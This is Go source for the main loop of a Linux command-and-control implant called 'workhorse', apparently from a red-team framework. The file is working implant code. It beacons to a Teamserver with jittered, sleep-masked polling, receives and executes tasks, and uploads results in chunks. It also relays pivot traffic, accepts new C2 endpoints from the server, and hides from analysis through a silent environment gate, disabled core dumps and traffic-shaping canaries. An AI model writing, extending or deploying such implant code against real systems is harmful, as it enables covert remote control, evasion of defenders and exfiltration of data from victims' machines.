// Command workhorse is the minimal M1 Linux implant: Noise_IK check-in,
// poll-based task pull and five read-only native capabilities.
package main

import (
	"context"
	"encoding/base64"
	"errors"
	"flag"
	"fmt"
	"log/slog"
	"math/rand"
	"os"
	"os/signal"
	"syscall"
	"time"

	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/timestamppb"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/harden"
	"github.com/cyberstrike/cyberstrike/internal/hbpolicy"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

// embeddedConfigB64 is injected by the Builder with -ldflags -X.
var embeddedConfigB64 string

func main() {
	_ = harden.DisableCoreDumps()
	if maybeRunBOFHelper() {
		os.Exit(0)
	}
	configPath := flag.String("config", "", "path to implant config (default: embedded config, or implant.json)")
	selfTest := flag.Bool("self-test", false, "run network-free config/capability smoke test and exit")
	flag.Parse()
	logger := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: slog.LevelInfo}))
	cfg, err := loadImplantConfig(*configPath)
	if err != nil {
		logger.Error("load config failed", "err", err)
		os.Exit(1)
	}
	if err := profilePreFlight(); err != nil {
		// Ghost environment gate: exit silently as a benign process rather
		// than revealing the C2 configuration or network endpoints.
		os.Exit(0)
	}
	if cfg.KillDateReached(time.Now()) {
		logger.Error("kill date reached", "kill_date_unix", cfg.KillDateUnix)
		os.Exit(1)
	}
	client, err := newImplantClient(cfg)
	if err != nil {
		logger.Error("init client failed", "err", err)
		os.Exit(1)
	}
	if *selfTest {
		if err := runSelfTest(cfg); err != nil {
			fmt.Fprintf(os.Stderr, "self-test failed: %v\n", err)
			os.Exit(1)
		}
		fmt.Printf("self-test ok version=%s mutation=%s listener=%s\n",
			mutatedAgentVersion(), mutationSummary(), cfg.ListenerID)
		return
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	if err := run(ctx, client, logger); err != nil {
		logger.Error("implant exited", "err", err)
		os.Exit(1)
	}
}

func run(ctx context.Context, c *implantClient, logger *slog.Logger) error {
	ring := newExecutedRing(128)
	cancelled := newBoundedIDSet(256)
	rt := newTaskRuntime(ctx, executeTaskContext, cancelled, int(c.cfg.MaxConcurrentTasks))
	defer rt.Close()
	pivots := newImplantPivot(logger)
	blobOut := newBlobOutbox()
	var pending []*pb.TaskResult
	var pendingControls []*pb.ControlMessage
	backoff := time.Second
	const maxBackoff = 15 * time.Second
	statsStart := time.Now()
	var completedTasks, failedTasks, pollCount uint64
	var nextTelemetryAt time.Time // zero: emit telemetry on the first successful poll

	// queueResult records a finished result in the dedupe ring. Small results
	// ride inline in the next poll bundle; large ones start a chunked blob
	// transfer instead so the poll body stays well under the carrier cap.
	queueResult := func(res *pb.TaskResult) {
		ring.Put(res)
		if blobOut.ShouldStream(len(res.GetPayload())) {
			blobOut.Enqueue(res)
			logger.Info("task result queued for blob transfer", "task_id", res.GetTaskId(), "bytes", len(res.GetPayload()))
			return
		}
		pending = append(pending, res)
	}

	// drainCompleted moves finished task results from the runtime into the
	// poll loop's own ring/pending state (single writer: the poll loop).
	drainCompleted := func() {
		for _, res := range rt.Drain() {
			if res.GetErrorCode() == pb.SemanticErrorCode_SEMANTIC_ERROR_CODE_OK {
				completedTasks++
			} else {
				failedTasks++
			}
			queueResult(res)
			logger.Info("task completed", "task_id", res.GetTaskId(), "error_code", res.GetErrorCode().String())
		}
	}

	for {
		if ctx.Err() != nil {
			return nil
		}
		if c.cfg.KillDateReached(time.Now()) {
			return errors.New("implant: kill date reached")
		}
		drainCompleted()
		if c.sessionID == "" {
			if err := c.handshake(ctx, 0); err != nil {
				if ctx.Err() != nil {
					return nil
				}
				logger.Warn("handshake failed", "err", err, "retry_in", backoff.String())
				if !sleepCtx(ctx, backoff) {
					return nil
				}
				backoff *= 2
				if backoff > maxBackoff {
					backoff = maxBackoff
				}
				continue
			}
			backoff = time.Second
			logger.Info("session established", "session_id", c.sessionID, "key_epoch", c.epoch, "transport", "ready")
		}

		// Transport key ratchet: either the server asked through
		// KeyEpochNotice or the implant-side thresholds were reached.
		if c.epoch > 0 && c.rekeyTo <= c.epoch && c.shouldRekey(time.Now()) {
			c.rekeyTo = c.epoch + 1
		}
		if c.rekeyTo > c.epoch {
			if err := c.handshake(ctx, c.rekeyTo); err != nil {
				if ctx.Err() != nil {
					return nil
				}
				if errors.Is(err, errKeyEpochConflict) {
					// Our epoch hint is stale: start over and adopt the
					// server's persisted epoch on the next loop iteration.
					logger.Warn("rekey epoch conflict; resetting transport", "target_epoch", c.rekeyTo)
					c.resetTransport()
					continue
				}
				logger.Warn("rekey handshake failed", "err", err, "target_epoch", c.rekeyTo)
				if !sleepCtx(ctx, time.Second) {
					return nil
				}
				continue
			}
			logger.Info("transport rekeyed", "session_id", c.sessionID, "key_epoch", c.epoch,
				"server_key_epoch", c.serverKeyEpoch)
		}

		var resp *pb.FrameBundle
		probePoll := false
		telemetryDue := false
		probeDue := c.probeDue && c.stagedShaping != nil && !c.candidateActive
		if probeDue {
			// Step 3 canary probe: switch to the staged candidate shaping
			// profile for one minimal poll and report success/failure. On
			// failure restore the baseline immediately; the queued failure
			// report rides the next baseline poll and drives auto-rollback.
			c.probeDue = false
			if c.activateStagedProfile() {
				c.stagedShaping.attempts++
				probeBundle, berr := buildPollBundle(c, nil, nil, nil)
				if berr != nil {
					pendingControls = append(pendingControls, c.finishProbeFailure(0, berr.Error(), "E_PROFILE_BLOCKED"))
					logger.Warn("shaping canary probe encode failed; restored baseline", "err", berr)
				} else {
					probeResp, probeStatus, probeErr := c.pollProbe(ctx, probeBundle)
					if probeErr != nil {
						report := c.finishProbeFailure(probeStatus, probeErr.Error(), "E_PROFILE_BLOCKED")
						pendingControls = append(pendingControls, report)
						logger.Warn("shaping canary probe failed; restored baseline", "status", probeStatus, "err", probeErr)
						if ctx.Err() != nil {
							return nil
						}
						if !sleepCtx(ctx, 150*time.Millisecond) {
							return nil
						}
						continue
					}
					resp = probeResp
					probePoll = true
					pendingControls = append(pendingControls, c.probeReportForStaged(true, probeStatus, "", ""))
					logger.Info("shaping canary probe succeeded", "profile", c.stagedShaping.profileID,
						"version", c.stagedShaping.version, "attempt", c.stagedShaping.attempts)
				}
			}
		}
		if !probePoll {
			outFrames := pivots.DrainOutbound(32, 256<<10)
			outFrames = append(outFrames, l3Relays.DrainOutbound(32, 256<<10)...)
			blobOut.UploadOOB(ctx, c.http)
			blobControls, blobFrames := blobOut.Collect()
			controls := pendingControls
			if len(blobControls) > 0 {
				controls = make([]*pb.ControlMessage, 0, len(pendingControls)+len(blobControls))
				controls = append(controls, pendingControls...)
				controls = append(controls, blobControls...)
			}
			outFrames = append(outFrames, blobFrames...)
			telemetryDue = nextTelemetryAt.IsZero() || !time.Now().Before(nextTelemetryAt)
			if telemetryDue {
				running, queued := rt.Snapshot()
				tf, terr := buildTelemetryFrame(telemetrySnapshot{
					UptimeSec: int64(time.Since(statsStart).Seconds()), SleepSec: c.sleepSec,
					JitterPct: c.jitterPct, KeyEpoch: c.epoch, PollCount: pollCount,
					TasksCompleted: completedTasks, TasksFailed: failedTasks,
					TasksRunning: running, TasksQueued: queued, BlobPending: blobOut.Pending(),
					PivotsActive: pivots.Active(), TrafficBlobKbps: c.blobKbps,
					TrafficTasksMin: c.tasksPerMin, InteractiveBoost: rt.InteractiveBoosted() || pivots.PTYActive() > 0,
				})
				if terr != nil {
					logger.Warn("telemetry frame encode failed", "err", terr)
				} else {
					outFrames = append(outFrames, tf)
				}
			}
			bundle, berr := buildPollBundle(c, pending, controls, outFrames)
			if berr != nil {
				return berr
			}
			pollResp, err := c.poll(ctx, bundle)
			if err != nil {
				if c.candidateActive {
					// A candidate-shaped poll failed after a successful probe
					// (for example the Teamserver rolled back or the path was
					// blocked mid-rollout): restore the baseline and report.
					report := c.finishProbeFailure(0, err.Error(), "E_PROFILE_BLOCKED")
					pendingControls = append(pendingControls, report)
					logger.Warn("candidate shaping poll failed; restored baseline", "err", err)
					if ctx.Err() != nil {
						return nil
					}
					if !sleepCtx(ctx, 150*time.Millisecond) {
						return nil
					}
					continue
				}
				if errors.Is(err, errTransportLost) {
					logger.Warn("transport lost; re-handshaking")
					pivots.CloseAll()
					l3Relays.CloseAll()
					rt.AbortAll()
					blobOut.OnTransportLost()
					c.resetTransport()
					continue
				}
				if ctx.Err() != nil {
					return nil
				}
				logger.Warn("poll failed", "err", err)
				if !sleepCtx(ctx, time.Second) {
					return nil
				}
				continue
			}
			resp = pollResp
			pending = nil
			pendingControls = nil
			pollCount++
			if telemetryDue {
				nextTelemetryAt = time.Now().Add(telemetryInterval)
			}
		} else {
			pollCount++
		}
		drainCompleted()

		for _, frame := range resp.GetFrames() {
			if frame.GetHeader().GetType() == pb.FrameType_FRAME_TYPE_CONTROL {
				var cm pb.ControlMessage
				if err := proto.Unmarshal(frame.GetPayload(), &cm); err != nil {
					logger.Warn("bad control frame", "err", err)
					continue
				}
				if dir := cm.GetShapingDirective(); dir != nil {
					if report := c.applyShapingDirective(dir, logger); report != nil {
						pendingControls = append(pendingControls, report)
					}
					continue
				}
				if ack := cm.GetBlobInitAck(); ack != nil && ack.GetOobEndpoint() != "" {
					logger.Info("blob oob handoff offered", "transfer_id", ack.GetTransferId(),
						"chunks", ack.GetOobChunkCount(), "chunk_size", ack.GetOobChunkSize())
				}
				blobOut.HandleControl(&cm)
				if upd := cm.GetUpdateEndpoints(); upd != nil {
					c.SetEndpoints(upd.GetEndpoints())
					logger.Info("endpoints updated", "count", len(upd.GetEndpoints()),
						"generation", upd.GetRolloutGeneration())
					continue
				}
				if hp := cm.GetHeartbeatPolicy(); hp != nil {
					if err := c.applyHeartbeatPolicy(hp); err != nil {
						logger.Warn("heartbeat policy rejected", "err", err)
					} else {
						logger.Info("heartbeat policy applied", "sleep_sec", c.sleepSec, "jitter_pct", c.jitterPct,
							"work_window", c.workWindow, "long_tail_pct", c.longTailPct)
					}
					continue
				}
				if kn := cm.GetKeyEpochNotice(); kn != nil {
					if kn.GetKeyEpoch() > c.epoch {
						c.rekeyTo = kn.GetKeyEpoch()
						logger.Info("server requested transport rekey", "target_epoch", c.rekeyTo)
					}
					continue
				}
				if su := cm.GetServerKeyUpdate(); su != nil {
					applied, keyErr := c.applyServerKeyUpdate(su)
					if keyErr != nil {
						logger.Warn("server key update rejected", "epoch", su.GetEpoch(), "err", keyErr)
					} else if applied {
						logger.Info("server key update adopted", "server_key_epoch", c.serverKeyEpoch,
							"rekey_target", c.rekeyTo)
					}
					continue
				}
				if tp := cm.GetTrafficPolicy(); tp != nil {
					c.blobKbps = tp.GetBlobKbps()
					c.tasksPerMin = tp.GetTasksPerMin()
					blobOut.SetBlobKbps(c.blobKbps)
					rt.SetTasksPerMin(int(c.tasksPerMin))
					logger.Info("traffic policy applied", "blob_kbps", c.blobKbps, "tasks_per_min", c.tasksPerMin)
					continue
				}
				if replies := handleTaskControl(&cm, ring, cancelled, rt); len(replies) > 0 {
					pendingControls = append(pendingControls, replies...)
				}
				continue
			}
			if frame.GetHeader().GetType() == pb.FrameType_FRAME_TYPE_PIVOT {
				if err := pivots.HandleFrame(frame); err != nil {
					logger.Warn("pivot frame failed", "err", err)
				}
				continue
			}
			if frame.GetHeader().GetType() == pb.FrameType_FRAME_TYPE_RELAY {
				if err := l3Relays.HandleFrame(frame); err != nil {
					logger.Warn("relay frame failed", "err", err)
				}
				continue
			}
			if frame.GetHeader().GetType() != pb.FrameType_FRAME_TYPE_TASK {
				continue
			}
			var dispatch pb.TaskDispatch
			if err := proto.Unmarshal(frame.GetPayload(), &dispatch); err != nil {
				logger.Warn("bad task dispatch", "err", err)
				continue
			}
			id := dispatch.GetTaskId()
			if rt.IsCancelled(id) {
				logger.Info("task dispatch skipped: cancelled before execution", "task_id", id)
				continue
			}
			if cached := ring.Get(id); cached != nil {
				queueResult(cached)
				continue
			}
			outcome, immediate := rt.Submit(&dispatch)
			switch outcome {
			case submitQueued:
				logger.Info("task accepted", "task_id", id, "capability", dispatch.GetCapabilityId())
			case submitDuplicate:
				logger.Info("duplicate task dispatch ignored", "task_id", id)
			case submitCancelled:
				logger.Info("task dispatch skipped: cancelled", "task_id", id)
			case submitQueueFull:
				queueResult(immediate)
				logger.Warn("task queue full", "task_id", id, "capability", dispatch.GetCapabilityId())
			}
		}
		drainCompleted()
		if c.probeRetryAfterReport && c.stagedShaping != nil && !c.candidateActive {
			c.probeRetryAfterReport = false
			if c.stagedShaping.attempts < c.stagedShaping.maxFailures {
				c.probeDue = true
			}
		}

		if len(pending) > 0 || len(pendingControls) > 0 || blobOut.Pending() || pivots.Active() > 0 || pivots.Pending() || l3Relays.Busy() {
			if !sleepCtxOrWake(ctx, rt.Wake(), 50*time.Millisecond) {
				return nil
			}
		} else if c.probeDue || c.probeRetryAfterReport {
			if !sleepCtxOrWake(ctx, rt.Wake(), 25*time.Millisecond) {
				return nil
			}
		} else if (c.candidateActive || c.stagedShaping != nil) &&
			(c.rolloutDeadline.IsZero() || time.Now().Before(c.rolloutDeadline.Add(10*time.Second))) {
			// Wait briefly for the Teamserver commit/rollback decision while a
			// canary candidate is active instead of entering a long idle sleep.
			if !sleepCtxOrWake(ctx, rt.Wake(), 250*time.Millisecond) {
				return nil
			}
		} else if rt.Active() {
			// Work is in progress: keep polling so cancellation and probes
			// reach the target promptly without busy-looping. Capabilities
			// with requires_interactive_boost accelerate the cadence.
			delay := 500 * time.Millisecond
			if rt.InteractiveBoosted() {
				delay = 100 * time.Millisecond
			}
			if !sleepCtxOrWake(ctx, rt.Wake(), delay) {
				return nil
			}
		} else {
			sleepDur := nextIdleSleep(time.Now(), jitteredSleep(c), c.window)
			guard, maskErr := sealSleepState(c, ring)
			if maskErr != nil {
				logger.Warn("sleep mask seal failed", "err", maskErr)
			}
			slept := profileSleepWithGuard(ctx, rt.Wake(), sleepDur, guard, ring)
			if guard != nil {
				if restoreErr := guard.Restore(c, ring); restoreErr != nil {
					logger.Error("sleep mask restore failed", "err", restoreErr)
					c.resetTransport()
				}
				guard.Destroy()
			}
			if !slept {
				return nil
			}
		}
	}
}

func buildPollBundle(c *implantClient, pending []*pb.TaskResult, controls []*pb.ControlMessage, pivotFrames []*pb.Frame) (*pb.FrameBundle, error) {
	bundle := &pb.FrameBundle{Version: wire.BundleVersion}
	hb := &pb.Heartbeat{
		SessionId: c.sessionID, SleepSec: c.sleepSec, JitterPct: c.jitterPct,
		SentAt: timestamppb.Now(), AgentVersion: mutatedAgentVersion(),
	}
	hbPayload, err := wire.MarshalDeterministic(&pb.ControlMessage{Body: &pb.ControlMessage_Heartbeat{Heartbeat: hb}})
	if err != nil {
		return nil, err
	}
	bundle.Frames = append(bundle.Frames, &pb.Frame{
		Header: &pb.FrameHeader{
			Version: wire.FrameVersion, Type: pb.FrameType_FRAME_TYPE_CONTROL,
			Priority: pb.FramePriority_FRAME_PRIORITY_P0, Sequence: 1, PayloadSize: uint32(len(hbPayload)),
		},
		Payload: hbPayload,
	})
	seq := uint64(2)
	for _, cm := range controls {
		payload, err := wire.MarshalDeterministic(cm)
		if err != nil {
			return nil, err
		}
		bundle.Frames = append(bundle.Frames, &pb.Frame{
			Header: &pb.FrameHeader{
				Version: wire.FrameVersion, Type: pb.FrameType_FRAME_TYPE_CONTROL,
				Priority: pb.FramePriority_FRAME_PRIORITY_P0, Sequence: seq, PayloadSize: uint32(len(payload)),
			},
			Payload: payload,
		})
		seq++
	}
	for _, res := range pending {
		payload, err := wire.MarshalDeterministic(res)
		if err != nil {
			return nil, err
		}
		bundle.Frames = append(bundle.Frames, &pb.Frame{
			Header: &pb.FrameHeader{
				Version: wire.FrameVersion, Type: pb.FrameType_FRAME_TYPE_TASK,
				Priority: pb.FramePriority_FRAME_PRIORITY_TASK_RESULT, Sequence: seq,
				TaskId: res.GetTaskId(), PayloadSize: uint32(len(payload)),
			},
			Payload: payload,
		})
		seq++
	}
	bundle.Frames = append(bundle.Frames, pivotFrames...)
	return bundle, nil
}

func jitteredSleep(c *implantClient) time.Duration {
	base := time.Duration(c.sleepSec) * time.Second
	if base <= 0 {
		base = time.Second
	}
	if base < 200*time.Millisecond {
		base = 200 * time.Millisecond
	}
	jitter := time.Duration(c.jitterPct) * base / 100
	d := base
	if jitter > 0 {
		delta := time.Duration(rand.Int63n(int64(2*jitter)+1)) - jitter
		d = base + delta
		if d < 100*time.Millisecond {
			d = 100 * time.Millisecond
		}
	}
	if c.longTailPct > 0 {
		d = hbpolicy.LongTailDelay(d, c.longTailPct, rand.Float64())
	}
	return d
}

func sleepCtx(ctx context.Context, d time.Duration) bool {
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}

// sleepCtxOrWake waits up to d, returning early (true) when the runtime
// signals that a task finished. It returns false only when ctx is done.
func sleepCtxOrWake(ctx context.Context, wake <-chan struct{}, d time.Duration) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-wake:
		return true
	case <-timer.C:
		return true
	}
}

func loadImplantConfig(path string) (provision.ImplantConfig, error) {
	if path != "" {
		cfg, err := provision.LoadConfig(path)
		if err != nil {
			return cfg, err
		}
		cfg.ConfigPath = path
		return cfg, nil
	}
	if embeddedConfigB64 != "" {
		raw, err := base64.StdEncoding.DecodeString(embeddedConfigB64)
		if err != nil {
			return provision.ImplantConfig{}, fmt.Errorf("implant: decode embedded config: %w", err)
		}
		cfg, err := provision.ParseConfig(raw)
		cfg.ConfigPath = "implant.json"
		return cfg, err
	}
	cfg, err := provision.LoadConfig("implant.json")
	cfg.ConfigPath = "implant.json"
	return cfg, err
}
